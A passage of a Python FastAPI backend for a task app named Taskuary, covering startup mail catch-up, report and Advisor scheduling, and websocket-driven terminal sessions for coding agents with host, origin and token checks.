    # Waiting belongs to the explicit action's correctness gate, not the connector fetch lane.
    # Background ticks can claim and fetch this connector while its earlier rows are triaged.
    if ticket is None: return False
    if wait:
        remaining = max(0, deadline - time.monotonic())
        if not ticket.wait(remaining) or ticket.error: return False
        remaining = max(0, deadline - time.monotonic())
        if not ingest_mod.await_quiet(target_store, fresh_channels, timeout=remaining): return False
    return added


def _catchup_hours(ceiling_days: int) -> float:
    """How far past the watermark startup actually needs to reach: the time the app was CLOSED,
    not the full `startup_sync_days` ceiling. Reopening ten minutes after closing used to re-read
    three days of every mailbox (dedupe threw it all away, slowly - the whole timeline sat behind
    a 'catching up' banner for it). Under an hour of gap is what the watermark already covers.

    Hours, not days. Rounding the gap UP to a whole day and then measuring it from `now` reached
    back behind the watermark by the rounding: closed 8.75h, it asked Graph for 24h and pulled 272
    messages the database already had to keep 93 (the owner's mailbox, 2026-09-17). The gap plus
    channels.STARTUP_OVERLAP is the whole question - the ceiling only ever caps it."""
    last = max((str(s.get('LastPolledAt') or '') for s in store.list_sources()), default='')
    ceiling = ceiling_days * 24
    if not last: return ceiling
    try: gap_h = (datetime.now() - datetime.fromisoformat(last.replace(' ', 'T'))).total_seconds() / 3600
    except ValueError: return ceiling
    from .channels import STARTUP_OVERLAP
    return 0 if gap_h <= 1 else min(ceiling, gap_h + STARTUP_OVERLAP.total_seconds() / 3600)


REPORT_TICK = 60                # seconds between looks at which reports are due - is_due does the rest
_REPORTS_BUSY = threading.Lock()


def report_pass(startup: bool = False) -> int | None:
    """Every report that is due, then the phone's morning line. On the reports' OWN clock: they ran
    inside the mail poll, so turning the mail poll off stopped every report and turning startup catch-up
    off stopped every "on app start" one (the owner, 2026-09-27). A startup pass WAITS for a running
    pass rather than being dropped - it is the only one that runs the "on app start" reports."""
    # the demo is a made-up world with its report rows already in it: nothing there runs on a clock, and an
    # Advisor posting into it mid-session moved the rows a visitor (and the browser tests) were reading
    if demo.enabled() or not _REPORTS_BUSY.acquire(blocking=startup): return None
    try:
        n = run_due_reports(store, startup)
        try:
            from . import remote_assistant
            remote_assistant.morning_line(store)
        except Exception as e: logger.warning(f'the morning line was skipped: {e}')
        return n
    finally: _REPORTS_BUSY.release()


ADVISOR_TICK = 15 * 60          # seconds between looks at the Advisor's own passes - each is daily or weekly and says when it is due
_ADVISOR_BUSY, _ADVISOR_AT = threading.Lock(), [0.0]


def advisor_pass(now: float = None) -> bool:
    """The Advisor's own passes - the job ideas (lookout.tick) and the workstreams kept current (wsboot.tick) - on the reports' clock,
    on a thread of their own: two model calls must never hold the reports' lock. They lived in a branch of assistant.run the scheduler
    never takes, and the job-ideas pass had never run on a live home (2026-11-03). True when a pass started."""
    now = time.monotonic() if now is None else now
    if demo.enabled() or now - _ADVISOR_AT[0] < ADVISOR_TICK or not _ADVISOR_BUSY.acquire(blocking=False): return False
    _ADVISOR_AT[0] = now
    def go():
        try:
            # ...AND WHAT THE OWNER'S VERDICTS TAUGHT IS CONSOLIDATED ON THIS CLOCK TOO (the readiness review, 2026-11-14): reflection ran from
            # the startup catch-up alone, so an app left open all week learned nothing until a restart. Its own rule says when it is due
            # (learning.reflect_if_due: once a day, never on silence); unasked work, so it waits past the day's ceiling as the Advisor does
            from . import assistant, brainroute
            try:
                if not brainroute.auto_held(store):
                    learning.reflect_if_due(store)
                    learning.drive(store)        # ...what he is driving, its own once a day: behind a reflection that had run it was never read
            except Exception as e: logger.warning(f'reflection failed: {e}')
            assistant.clock(store)
        except Exception as e: logger.warning(f"the Factory's own pass failed: {e}")
        finally: _ADVISOR_BUSY.release()
    threading.Thread(target=go, daemon=True, name='advisor-clock').start()
    return True


def reports_forever():
    """The reports' clock. The first pass is the startup one (catch_up_on_startup runs it behind the
    mail), so this waits a tick before its first look."""
    while True:
        time.sleep(REPORT_TICK)
        if spawn.closing(): continue
        try: report_pass()
        except Exception as e: logger.warning(f'scheduled report pass failed: {e}')   # a bad pass must not end the loop
        try: advisor_pass()
        except Exception as e: logger.warning(f"the Factory's clock failed: {e}")


@app.post('/api/reports/due')
def reports_due(background: BackgroundTasks):
    """The Reports tab's "Run due now": the reports that are owed, and nothing else - not a mail sync."""
    if _REPORTS_BUSY.locked(): return {'report': 'busy'}
    background.add_task(report_pass)
    return {'report': 'running'}


def _heal_ended():
    """A task whose PR or issue already ended, held open by the old close-out rule. Run on the catch-up's thread, never
    in the lifespan: closing a task can write its wrap-up with the AI, and eight of them held the first page back a
    minute (the owner, 2026-09-28)."""
    try:
        from .channels import heal_upstream_ended
        heal_upstream_ended(store)
    except Exception as e: logger.warning(f'ended-item heal skipped: {e}')


def _agent_tier():
    "The models an earlier update guessed for a card, forgotten once (firstrun.forget_guessed)."
    from . import firstrun
    try: firstrun.forget_guessed(store)
    except Exception as e: logger.warning(f'guessed models not cleared: {e}')
    try: firstrun.hipaa_off_claude(store)
    except Exception as e: logger.warning(f"HIPAA AI's claude models not cleared: {e}")


def catch_up_on_startup():
    """Whatever arrived while the app was closed was polled by nobody, and Taskuary is not a
    service - it is a window you open. So opening it reaches back past the watermark - but only
    as far as the app was actually closed, with `startup_sync_days` (default 3) as the ceiling.
    0 turns the startup MAIL poll off; the reports owed at app start still run."""
    from . import skill_learn
    skill_learn.resume(store)
    try: days = int(store.get_setting('startup_sync_days') or 0)
    except ValueError: days = 0
    if days <= 0:
        t = threading.Thread(target=lambda: (_walk_settled(), _heal_ended(), _agent_tier(), report_pass(startup=True)), daemon=True)
        t.start()
        return t
    hours = _catchup_hours(days)
    # ...a home no source has polled yet was never closed: it reads back as far as the setting lets it (a new home said "catching up on the
    # 72.0 hour(s) it was closed", 2026-11-08)
    first = not any(s.get('LastPolledAt') for s in store.list_sources())
    logger.info(f"startup: {f'first read - reaching back {hours:.0f} hours' if first else 'incremental poll (closed under an hour)' if hours == 0 else f'catching up on the {hours:.1f} hour(s) it was closed'}")
    from . import welcome
    # the greeting waits for the mail: said mid catch-up it was "nothing new came in" on a Monday, spent and never corrected (B4)
    welcome.catch_up_began()
    def _catch_up():
        # Behind the new walk, on purpose - and no longer behind the WhatsApp grace, which kept the mail behind the reset
        # only by accident: it waited 8 s before the first mail on every launch, WhatsApp on or off (P11). Only the
        # WhatsApp poll waits now, and only for a bridge this launch started (messengers.poll_whatsapp -> wabridge.ready).
        _walk_settled()
        _heal_ended()
        _agent_tier()
        # EVERYTHING IN FIRST. A report is not the mail, and running the due ones inside this
        # pass charged their minutes to the catch-up: 27 hours of mail was 91 s of a 264 s
        # startup and six reports were the other 165 s, all of it behind one 'catching up on
        # the 27 hour(s)' banner (measured on the owner's box, 2026-09-19). So the catch-up
        # ENDS when the mail is in and judged...
        try: _poll_reports(hours, what=f'catching up on {hours:.0f}h closed' if hours else 'syncing')   # fits the sidebar's one sync line
        finally: welcome.catch_up_ended()      # the held greeting is said now, with the mail in
        # ...and the reports that were due take their own pass, on their own lock
        try: report_pass(startup=True)
        finally: welcome.startup_reports_done()      # the opening card stops saying the digest is being written
        # the Morning digest needs no call of its own anymore: it is a seeded REPORT, run by
        # the pass above like every other one. Consolidate what the verdicts taught next,
        # on the same once-a-day rhythm.
        try: learning.reflect_if_due(store)
        except Exception as e: logger.warning(f'reflection failed: {e}')
        # ...and the workstreams kept current, once a week: each section from its last two weeks, a quiet one put by, and the hat a new
        # connector or GitHub project brought noticed - added when sure (wsboot.tick, the owner 2026-11-01)
        from . import wsboot
        wsboot.tick(store)
    t = threading.Thread(target=_catch_up, daemon=True)
    t.start()
    return t                       # the caller may wait on it; startup itself never does


def _fold_habits():
    """The habits row that asked him to confirm learned lines, closed where it is still up (learning.close_habits_row)."""
    try: learning.close_habits_row(store)
    except Exception as e: logger.warning(f'habits row not closed: {e}')


def _heal_owner_docs():
    """The shipped docs read as a person on purpose - John Smith is the open-source example, not
    a token soup - and they stay that way until a REAL owner is known. The moment one is (the
    owner card, or a name typed into SOUL.md), the docs convert themselves once per launch: the
    placeholder and the known name both sweep into {{owner}} tokens, so every mention follows
    the one setting from then on. "Johnson Controls" is not a name match; owner prose survives."""
    try:
        soul = store.get_doc('soul') or ''
        if not (store.get_setting('owner_name') or '').strip():
            name = store_mod.owner_from_soul(soul)
            if name and name not in ('the owner', 'John Smith'):   # John Smith IS the placeholder
                store.set_setting('owner_name', name, 'startup')
                em = store_mod.email_from_soul(soul)
                if em and em != 'john.smith@example.com': store.set_setting('owner_email', em, 'startup')
        who = store.owner()
        if who['owner'] in ('the owner', '', 'John Smith') or '{{' in who['owner']:
            return                                    # nobody real named yet: the example stands
        for doc in store_mod.OWNER_DOCS:
            raw = store.get_doc(doc)
            if not raw: continue
            t = store_mod.retoken_doc(raw, 'John Smith', 'john.smith@example.com')
            t = store_mod.retoken_doc(t, who['owner'], who['owner_email'])
            if t != raw:
                # tokenizing a name is not editing the document: a doc nobody has touched stays
                # 'template' so shipped improvements keep reaching it (store seeds it afresh each
                # launch and this pass tokenizes it again - idempotent, and current)
                store.save_doc(doc, t, 'template' if store.doc_owner(doc) == 'template' else 'startup')
                logger.info(f'{doc}.md: owner names converted to tokens (owner: {who["owner"]})')
    except Exception as e:
        logger.warning(f'owner-doc heal failed: {e}')


def _refresh_soul_connections():
    """The connections block in SOUL.md is GENERATED text, so a fix to its wording has to reach
    installs that never touch a connector again - refresh it once per launch. The owner's own
    prose outside the markers is untouched, as always."""
    from .docsync import sync_connections, sync_projects
    from .projects import backfill
    try:
        sync_connections(store, 'startup')
        backfill(store)
        sync_projects(store, 'startup')
    except Exception as e: logger.warning(f'connection sync at startup failed: {e}')

@app.post('/api/ingest/poll')
def ingest_poll(background: BackgroundTasks):
    if _POLL_BUSY.locked(): return {'report': 'busy'}      # a pass is running; a second would be skipped anyway
    background.add_task(_poll_reports)
    return {'report': 'running'}

@app.get('/api/ingest/status')
def ingest_status():
    try: st = json.loads(store.get_setting('ingest_status') or '{"state": "idle"}')
    except ValueError: st = {'state': 'idle'}
    # a poll that died with the app leaves 'running' behind with nobody holding the lock - a
    # ghost the timeline banner would show forever (the poll sets the flag only AFTER taking
    # the lock, so running-but-unlocked is always a ghost). Heal it on read.
    if st.get('state') == 'running' and not (_POLL_BUSY.locked() or _quick_busy()):
        st = {'state': 'idle'}
        store.set_setting('ingest_status', json.dumps(st), 'system')
    # the cadence rides along so the timeline's caption can state the truth instead of a
    # hardcoded "every 10 min" that stayed on screen after somebody set the interval to 0
    every = poll_minutes()
    try:
        fetched_at = float(store.get_setting('ingest_last_fetch_completed_at'))
        if not 0 < fetched_at < float('inf'): fetched_at = None
    except (TypeError, ValueError): fetched_at = None
    # and the clock itself: when the last full poll ran and when the next is due, so the caption
    # can count down instead of asserting a cadence nobody could check
    return {'status': st, 'everyMinutes': every, 'lastPollAt': _LAST_POLL[0],
            'lastFetchCompletedAt': fetched_at,
            # what the last sync brought in ({n, hours, at}): the line says it for a moment after (syncTiming.syncLine)
            'brought': _BROUGHT.get(id(store)),
            # a source whose last read failed, so "checked 7:09" never covers for it (its card has the why)
            'failed': sorted({c['Type'] for c in store.list_connectors() if c.get('Active') and c.get('LastError')}),
            'nextPollAt': (_LAST_POLL[0] + every * 60) if every > 0 else None, 'now': time.time(),
            # the brain's last failure, until it answers again - setup's first sync stops on it (setupSync.js)
            'triageError': store.get_setting('triage_last_error') or '',
            'timelineFade': store.get_setting('timeline_fade') or 'normal'}  # how old rows dim (FeedView)

# ── interactive terminals (real pty + websocket; the headless runs live on /api/runs) ──
# And one socket for the rest of the UI: Timeline/Board/Studio subscribe instead of polling.
@app.websocket('/api/events/ws')
async def events_ws(ws: WebSocket):
    """feed-changed, task-changed, run-tail. Same Host/Origin/token questions as the terminal
    socket: a websocket is exempt from the same-origin policy, so a page that learned the token
    used to subscribe from anywhere (audit 2026-09-16)."""
    if not _ws_ok(ws): return await ws.close(code=4401)
    await ws.accept()
    try:
        await live_bus.serve(ws)
    except (WebSocketDisconnect, RuntimeError):
        pass


class TermBody(BaseModel):
    agent: str | None = None; brain: str | None = None; task_id: int | None = None; repo: str | None = None
    cwd: str | None = None; rows: int = 0; cols: int = 0; seed: bool = False   # 0: open it where the owner watches (terminal.opening_geometry)
    model: str | None = None; instruction: str | None = None

@app.get('/api/terminals')
def terminals(details: bool = True):
    return {'data': [t for t in hub_term.listing(details=details)
                     if (store.get_task(t.get('taskId')) or {}).get('SourceRef') != 'assistant:dock']}

@app.get('/api/terminals/{sid}/screen')
def terminal_screen(sid: str, lines: int = 32):
    """Read-only live terminal preview. It never types into or resizes the PTY."""
    out = hub_term.screen(sid, lines)
    if not out: raise HTTPException(404, 'terminal not found')
    return out

@app.post('/api/terminals')
def open_terminal(body: TermBody):
    """Spawn an agent CLI (or a plain shell) under a real pty. seed=true types the task's
    context in as the first line, so the agent starts on it and you keep talking."""
    tk = store.get_task(body.task_id) if body.task_id else None
    # Taskuary picks the checkout, not the agent: with no repo named, match the ask against the
    # SOUL.md repo map (which lives in this database, nowhere the agent can read).
    repo, why = body.repo, None
    if body.agent and tk and not repo and not body.cwd:
        row = store.get_agent(body.agent)
        repo, why = hub_term.guess_repo(store, body.task_id, json.loads((row or {}).get('Config') or '{}'))
    # seeding only makes sense for an agent CLI - a bare shell would just try to RUN the text.
    # This used to build its own thin prompt (title + summary, no message), which is exactly why
    # an agent started here went back to the API for the mail: it had not been given it.
    # It also used to slice the result to a flat 8000 characters - a second, silent cut on top of
    # seed_text's own (seed_text already bounds itself at SEED_CEILING and says so when it cuts).
    # One prompt builder, both doors: terminal.start_on_task (the dispatch door) never had this
    # slice, so raising DOC_CHARS made this door alone start chopping "Do NOT call the Taskuary
    # API" off the end, unmarked (test_start_session_seeds_the_same_full_prompt_as_dispatch,
    # 2026-09-17).
    seed_fn = ((lambda cwd: hub_term.seed_text(store, body.task_id, body.instruction, repo, cwd,
                                                cli=hub_term.cli_named(json.loads((store.get_agent(body.agent) or {}).get('Config') or '{}'))))
               if body.seed and body.agent and tk else None)
    # this is the owner's door (agents dispatch through terminal.start_on_task): a session opened
    # here is one they sit in, so the task is theirs to end - whichever dialog or button it came from
    from . import selfclose as _sc
    if tk: _sc.claim(store, body.task_id, ACTOR)
    try:
        t = hub_term.open_session(store, body.agent, body.task_id, repo, body.cwd, body.rows, body.cols,
                                  ACTOR, body.model, seed_fn=seed_fn, brain=body.brain)
    except (ValueError, RuntimeError, FileNotFoundError) as e:
        # a CLI you configured but never installed is the common one - say which, don't 500
        raise HTTPException(422, str(e))
    # This is the task page's Start session door (dispatch uses terminal.start_on_task). Opening
    # a real session is an explicit restart: the live agent belongs in progress even when this
    # task had already been marked done, waiting or dropped.
    if tk and tk.get('Status') != 'in_progress':
        store.update_task(body.task_id, {'Status': 'in_progress'}, ACTOR)
    if seed_fn:
        store.add_comment(body.task_id, ACTOR, 'human',
                          f'Opened an interactive {t.label} session in {t.cwd}' + (f' - {why}.' if why else '.'))
    return t.info()

class WrapBody(BaseModel):
    task_id: int | None = None; close: bool = True
    # Mark done on a live session writes the report and then closes the task, and the close dismisses every draft -
    # so a reply drafted here would be a model call thrown away, or worse, land after the close on a done task
    no_reply: bool = False
    # THE WRITE-UP RUNS BEHIND THE PRESS (writeup.py, 2026-10-20): the answer comes back once the session is harvested, the job
    # writes it up, and `then_close` closes the task after it through task.complete - Mark done on a live agent, Close agent
    background: bool = False; then_close: bool = False

def _wrap_task(tid: int, close: bool, sid: str = None, no_reply: bool = False, background: bool = False, then_close: bool = False):
    "The route's thin end of wrapup.wrap."
    try:
        if background:
            from . import writeup
            if close: raise ValueError('a write-up in the background keeps the task open; then_close closes it after')
            return writeup.start(store, tid, close=then_close, actor=ACTOR, no_reply=no_reply, sid=sid)
        return end_task(store, tid, close, ACTOR, sid, no_reply=no_reply)
    except ValueError as e: raise HTTPException(422, str(e))


def _gen_on_card(tid: int) -> bool:
    "Does this coding task run on an AI card - as started, saved, or as its next start would (general.on_card)?"
    from . import general
    return bool(general.on_card(store, store.get_task(tid)))


def _pause_task(tid: int, sid: str = None):
    if not tid or not store.get_task(tid): raise HTTPException(422, 'this session is not on a task')
    # A general session already persists every turn. Pausing it only has to close the live
    # provider session; its complete conversation is the handover when the owner resumes.
    from . import general
    task = store.get_task(tid) or {}
    assistant = general.session_for(tid) if general.handles(task) else None
    # ...and it is the handover whether or not a provider session is still live: an API turn keeps
    # none once it has answered, and this used to fall through and refuse (owner, 2026-09-07).
    if assistant or (general.handles(task) and general.chat_rows(store, tid)):
        history = general.history(store, tid)
        note = next((m['content'][0]['text'] for m in reversed(history)
                     if m.get('role') == 'assistant' and m.get('content')), '')
        if assistant: hub_term.close(assistant.sid)
        store.add_comment(tid, ACTOR, 'human', 'Paused the assistant session - the conversation is saved here for later.')
        store.audit('terminal', tid, 'pause', ACTOR,
                    detail={'sid': sid or getattr(assistant, 'sid', None), 'mode': 'assistant'})
        return {'pause': 'done', 'taskId': tid,
                'note': note or 'Conversation saved. Continue here when you are ready.'}
    text, agent, found = hub_term.transcript_for(store, tid)
    if not text.strip(): raise HTTPException(422, 'nothing to save - this task has no session transcript')
    note = pause_note(store, tid, text)
    if found: hub_term.close(found)
    store.add_comment(tid, agent, 'agent', f'{PAUSE_MARKER}\n{note}')
    store.add_comment(tid, ACTOR, 'human', 'Paused the session - picking this up later.')
    store.audit('terminal', tid, 'pause', ACTOR, detail={'sid': sid or found})
    return {'pause': 'done', 'taskId': tid, 'note': note}


@app.post('/api/tasks/{task_id}/wrap')
def wrap_task(task_id: int, body: WrapBody):
    """"We're done" - and it asks the agent NOTHING. The transcript is already on screen, so we
    take it, end the session, and file the agent's own last words as the report; the reply waits on
    you to send it. Typing a wrap-up prompt into
    the pty meant one more prompt to read, minutes of waiting, and a fresh chance for an agent you
    just stopped to go do more work."""
    return _wrap_task(task_id, body.close, no_reply=body.no_reply, background=body.background, then_close=body.then_close)

@app.post('/api/tasks/{task_id}/pause')
def pause_task(task_id: int, body: WrapBody):
    """Stop for now WITHOUT throwing the work away. Killing a session used to lose everything it
    had worked out - the pty dies, the scrollback goes, and the next session starts from nothing.
    This writes the handover note first (the agent's own last words, wrapup.pause_note), files it on the
    task, and hands it to whoever resumes: the next session is seeded with it. The task stays
    open - pausing is not finishing, so no report and no reply draft."""
    return _pause_task(task_id)

@app.post('/api/terminals/{sid}/wrap')
def wrap_terminal(sid: str, body: WrapBody):
    """Same thing, addressed by session - what the terminal pane itself has a handle on."""
    t = hub_term.get(sid)
    return _wrap_task(body.task_id or (t.task_id if t else None), body.close, sid, background=body.background, then_close=body.then_close)

@app.post('/api/terminals/{sid}/pause')
def pause_terminal(sid: str, body: WrapBody):
    t = hub_term.get(sid)
    return _pause_task(body.task_id or (t.task_id if t else None), sid)

@app.delete('/api/terminals/{sid}')
def close_terminal(sid: str):
    session = hub_term.get(sid)
    if not session: raise HTTPException(404, 'terminal not found')
    # X ends the worker, not the task. A deliberate Done/Wrap takes the routes above; a plain
    # close must immediately put abandoned in-progress work back in front of the owner.
    tid = getattr(session, 'task_id', None)
    if tid:
        hub_term.release_task(store, tid, ACTOR,
                              'Closed the agent session. The task is open again - nobody is working it.')
        from . import funnel as _funnel
        _funnel.invalidate()
    if not hub_term.close(sid): raise HTTPException(404, 'terminal not found')
    return {'ok': True}

@app.post('/api/tasks/{task_id}/agent/cancel')
def cancel_task_agent(task_id: int):
    """Stop THIS TURN of a coding session over ACP (acpcoding.py): session/cancel - the conversation stays, and what is typed next carries
    on. A pty's turn is stopped by the key its CLI stops on, Esc - the x on the turn was the one stop left there and did nothing (the owner,
    2026-11-10: "we should have x button for agent to stop in middle of the work"); the session itself ends at /agent/stop."""
    return {'stopped': turnend.stop(store, task_id)}

@app.post('/api/tasks/{task_id}/agent/stop')
def stop_task_agent(task_id: int):
    """End only the current worker. The task and reply are separate state machines."""
    task = store.get_task(task_id)
    if not task: raise HTTPException(404, 'task not found')
    _refresh_chat_context(task_id=task_id)
    live = hub_term.session_for(task_id)
    if not live or not getattr(live, 'alive', False):
        return {'stopped': False, 'taskStatus': task.get('Status')}
    sid = live.sid
    label = getattr(live, 'label', None) or getattr(live, 'agent', None) or 'agent'
    stopped = bool(hub_term.close(sid))
    if stopped:
        from . import workerstate as ws
        ws.record(store, task_id, sid, 'stopped', text='stopped by the owner', source='owner')   # never a completion (PW-222)
        # ...and the task is no longer being worked. Nothing moved it out of 'in_progress' and the
        # run row stayed 'running', so the pipe showed "agent working" on a task with no session and
        # nothing for the owner to do, for ever (the 2026-09-03 break test).
        for r in store.list_runs(task_id):
            if r.get('Status') == 'running': store.update_run(r['RunId'], {'Status': 'stopped'}, finished=True)
        if task.get('Status') == 'in_progress':
            store.update_task(task_id, {'Status': 'open'}, ACTOR)
        hub_term.release_held(store, task_id, ACTOR)          # a reply held while it worked is back for your yes (A6)
        store.add_comment(task_id, ACTOR, 'human',
                          f'Stopped the {label} session. The task is open again - nobody is working it.'
                          if task.get('Status') == 'in_progress' else f'Stopped the {label} session. The task remains {task.get("Status")}.')
        store.audit('terminal', task_id, 'stop', ACTOR,
                    detail={'sid': sid, 'agent': getattr(live, 'agent', None),
                            'taskStatus': task.get('Status')})
    return {'stopped': stopped, 'taskStatus': (store.get_task(task_id) or {}).get('Status')}

def _ws_ok(ws: WebSocket) -> bool:
    """The HTTP middleware never runs for a websocket, so the same three questions are asked here.
    A browser cannot put a header on a websocket, so the token rides on the query string - but a
    caller that CAN set headers (the test client, a script) may send it that way. Origin matters
    most of all here: a websocket is exempt from the same-origin policy, so any page may open one
    to localhost, and this socket is a keyboard attached to a coding agent (audit 2026-09-02, F03).
    """
    if demo.enabled(): return True
    if not guard.host_ok(ws.headers.get('host'), cfg['server']): return False
    if not guard.origin_ok(ws.headers): return False
    # a stranger's session is refused every socket, even on an install with no owner token (R28)
    if any(guard.stranger_tid(cfg['server'], v) is not None for v in (ws.query_params.get('token'), ws.headers.get('x-taskuary-token'))): return False
    tok = cfg['server'].get('token')
    return not tok or guard.token_matches(ws.query_params.get('token'), tok) \
        or guard.token_matches(ws.headers.get('x-taskuary-token'), tok)


# The pane fits itself to its box, so the pty grows after output exists. ConPTY keeps a grown
# viewport top-anchored (cursor on its old row, blank rows below) while xterm pulls scrollback
# in and moves the cursor down - the CLI's next cursor move then lands mid-pane. The pane fixes
# that with xterm's windowsPty option, but only if it knows which pty it is watching.
def geom_frame(t, owner):
    win = sys.platform == 'win32'
    # `free`: nobody drives it - a pane on screen that is not the owner takes it (TerminalView: a geom frame with free)
    return {'type': 'geom', 'rows': int(t.rows), 'cols': int(t.cols), 'owner': bool(owner), 'free': getattr(t, 'geom_owner', None) is None,
            'conpty': win,
            'build': sys.getwindowsversion().build if win else None}   # ConPTY reflows only from 21376; xterm follows the build

@app.websocket('/api/terminals/{sid}/ws')
async def terminal_ws(ws: WebSocket, sid: str):
    """Bytes out, keystrokes in. The HTTP token gate can't see websockets, so _ws_ok asks the
    same questions the middleware would have."""
    t = hub_term.get(sid)
    if not _ws_ok(ws): return await ws.close(code=4401)
    if not t: return await ws.close(code=4404)
    await ws.accept()
    q = asyncio.Queue()
    t.subscribe(asyncio.get_running_loop(), q)
    # An exit after this snapshot already has a subscriber. Its final bytes
    # and exit are scheduled together by the reader, in that order.
    already_ended = isinstance(t, hub_term.Term) and bool(t.ended)
    # The first pane on this session drives its geometry; the rest render at what it chose.
    # `q` is already a per-socket identity and is already dropped in `finally`, so it is the token.
    # Three duck-typed classes serve this socket - Term, GeneralSession and demo.Replay - and they
    # share no base, so the token is read tolerantly rather than declared on each of them.
    if getattr(t, 'geom_owner', None) is None: t.geom_owner = q
    owns_geometry = lambda: getattr(t, 'geom_owner', None) is q
    input_q = asyncio.Queue()
    send_lock = asyncio.Lock()
    delivered, inflight = 0, 0
    redraw_boundary = None
    redraw_quiet = None
    redraw_cap = None

    async def send_frame(frame):
        # Output and the ready barrier come from separate tasks. One lock makes their order on
        # the wire exactly the order expressed below.
        async with send_lock: await ws.send_json(frame)

    async def finish_redraw(delay: float):
        """Send ready after the resize-driven repaint goes quiet, not after resize() returns."""
        nonlocal redraw_boundary, redraw_quiet, redraw_cap
        try: await asyncio.sleep(delay)
        except asyncio.CancelledError: return
        if redraw_boundary is None: return
        redraw_boundary = None
        if redraw_quiet and redraw_quiet is not asyncio.current_task(): redraw_quiet.cancel()
        if redraw_cap and redraw_cap is not asyncio.current_task(): redraw_cap.cancel()
        redraw_quiet = redraw_cap = None
        await send_frame({'type': 'ready'})

    def begin_redraw():
        """Output beyond this point is the child's answer to a resize; `ready` follows it once it goes quiet (finish_redraw).
        EVERY resize, not just the first: Codex and Claude Code clear the screen and print their whole history again on each one,
        a few lines a frame, and a pane split beside Close out watched that scroll from the top (the owner, 2026-11-03). The pane
        holds its last frame until this barrier lands (TerminalView hold)."""
        nonlocal redraw_boundary, redraw_cap, redraw_quiet
        for k in (redraw_cap, redraw_quiet):
            if k: k.cancel()
        redraw_quiet = None
        redraw_boundary = delivered + inflight + q.qsize() + 1
        redraw_cap = asyncio.create_task(finish_redraw(.35))

    async def to_browser():
        nonlocal delivered, inflight, redraw_quiet, redraw_cap
        while True:
            data = await q.get()
            if data is None: return await send_frame({'type': 'exit'})
            if data is hub_term.RESIZED:
                delivered += 1; await send_frame(geom_frame(t, owns_geometry())); continue
            # Codex repaints its WHOLE screen for every keystroke, and ConPTY hands that back in
            # several reads. One websocket frame - and one xterm parse - per read meant a fast
            # sentence typed its own repaints into a backlog the echo had to queue behind, which
            # is what "typing is really slow" was. Drain whatever is already waiting and send it
            # as one ordered chunk, exactly as to_pty() does for keystrokes. Nothing is dropped:
            # this only changes how many frames the same bytes arrive in.
            chunks, ended, resized = [data], False, False
            while True:
                try: more = q.get_nowait()
                except asyncio.QueueEmpty: break
                if more is None: ended = True; break     # the exit marker keeps its place in the order
                if more is hub_term.RESIZED: resized = True; break   # ...and so does a resize: bytes before it, geom, bytes after
                chunks.append(more)
            inflight += 1
            try: await send_frame({'type': 'out', 'data': ''.join(chunks),
                                   # Devin accepts the argv prompt immediately but does not paint
                                   # it until its first model turn returns. Tell the pane the truth
                                   # during that otherwise blank-looking interval.
                                   'promptPending': hub_term.prompt_pending(t),
                                   'cli': hub_term.cli_of(t.argv)})
            finally: inflight -= 1
            delivered += len(chunks) + resized
            if resized: await send_frame(geom_frame(t, owns_geometry()))
            # Ignore output that was already queued when the resize began. The first new chunk
            # and every repaint chunk after it move the quiet barrier; ready follows the burst.
            if redraw_boundary is not None and delivered >= redraw_boundary:
                # The cap is only a no-output fallback. Once repaint bytes arrive, quiet after
                # the LAST chunk is the barrier; a fixed cap exposed a long Codex redraw while it
                # was still painting line by line.
                if redraw_cap:
                    redraw_cap.cancel()
                    redraw_cap = None
                if redraw_quiet: redraw_quiet.cancel()
                redraw_quiet = asyncio.create_task(finish_redraw(.09))
            if ended: return await send_frame({'type': 'exit'})
    pump = None

    async def to_pty():
        """Drain the socket independently of ConPTY and fold its queued keystrokes into one write.

        pywinpty writes are synchronous and can take a visible beat while Codex is repainting.
        Calling one directly from the receive loop made a fast sentence arrive one character per
        beat. The first character may still be in flight, but the rest collect here and cross the
        PTY in one ordered byte stream instead of paying that cost for every key.
        """
        while True:
            data = await input_q.get()
            chunks = [data]
            while True:
                try: chunks.append(input_q.get_nowait())
                except asyncio.QueueEmpty: break
            keys = ''.join(chunks)
            if hasattr(t, 'keyed'): t.keyed(keys)              # the owner's own draft: nothing is typed into it (terminal.owner_drafting)
            await asyncio.to_thread(t.write, keys)
    input_pump = asyncio.create_task(to_pty())
    try:
        # RENDERED, not raw (terminal.replay_text): the raw bytes of a full-screen TUI replay as
        # debris in a fresh xterm, and the live repaint then appends to that debris. Flagged as a
        # REPLAY so the browser holds the curtain over it until the live screen is up.
        # A geometry change can repaint the screen. None of that is the agent doing anything, and
        # counting it as output reset idle(): a session parked on a dialog read as working again
        # every time its card was opened (2026-09-03).
        t.quiet_for(ATTACH_QUIET)
        # Say who owns the geometry BEFORE any output: a pane that is not the owner must render at
        # the pty's width rather than fit its own box, or it wraps where the child did not - which
        # is the same corruption by a different road.
        await send_frame(geom_frame(t, owns_geometry()))
        if t.scrollback():
            # Drawn on the replay worker, never on the loop: here it froze every other socket - the Wall's typing - for
            # 1-5 s a pane. The send lock is held across the draw so live output that lands meanwhile still follows the
            # replay on the wire, as it did when nothing else could run.
            async with send_lock:
                snap = await asyncio.get_running_loop().run_in_executor(hub_term.REPLAYS, hub_term.replay_snapshot, t)
                if snap: await ws.send_json({'type': 'out', 'replay': True, 'data': snap,
                                             'promptPending': hub_term.prompt_pending(t),
                                             'cli': hub_term.cli_of(t.argv)})
        # Finish replay before draining queued output. A late synthetic exit
        # would otherwise jump ahead of pending call_soon_threadsafe callbacks.
        if already_ended: q.put_nowait(None)
        pump = asyncio.create_task(to_browser())
        first_resize = True
        while True:
            m = await ws.receive_json()
            if m.get('type') == 'in': input_q.put_nowait(m.get('data') or '')
            # A pane put out of sight stays connected so showing it again is instant - and must not keep the geometry while
            # it is away, or the surface you are looking at renders at the size of one you are not.
            elif m.get('type') == 'release':
                if owns_geometry():
                    t.geom_owner = None
                    # ...and every other pane is told it is free: the one on screen may have asked first and been refused, while
                    # this one still held it (the owner, 2026-10-15: the Wall's pane kept the size after switching back to Chat,
                    # and the task page drew Claude at the Wall cell's size - its input box below the pane)
                    for loop, other in list(getattr(t, 'subs', []) or []):
                        if other is q: continue
                        try: loop.call_soon_threadsafe(other.put_nowait, hub_term.RESIZED)
                        except RuntimeError: pass
            elif m.get('type') == 'resize':
                rows, cols = m.get('rows') or 32, m.get('cols') or 110
                # A free token is claimed by whoever asks next: close the task page and the Wall
                # inherits the pty rather than being stuck at the size the task page left behind.
                if getattr(t, 'geom_owner', None) is None: t.geom_owner = q
                if not owns_geometry():
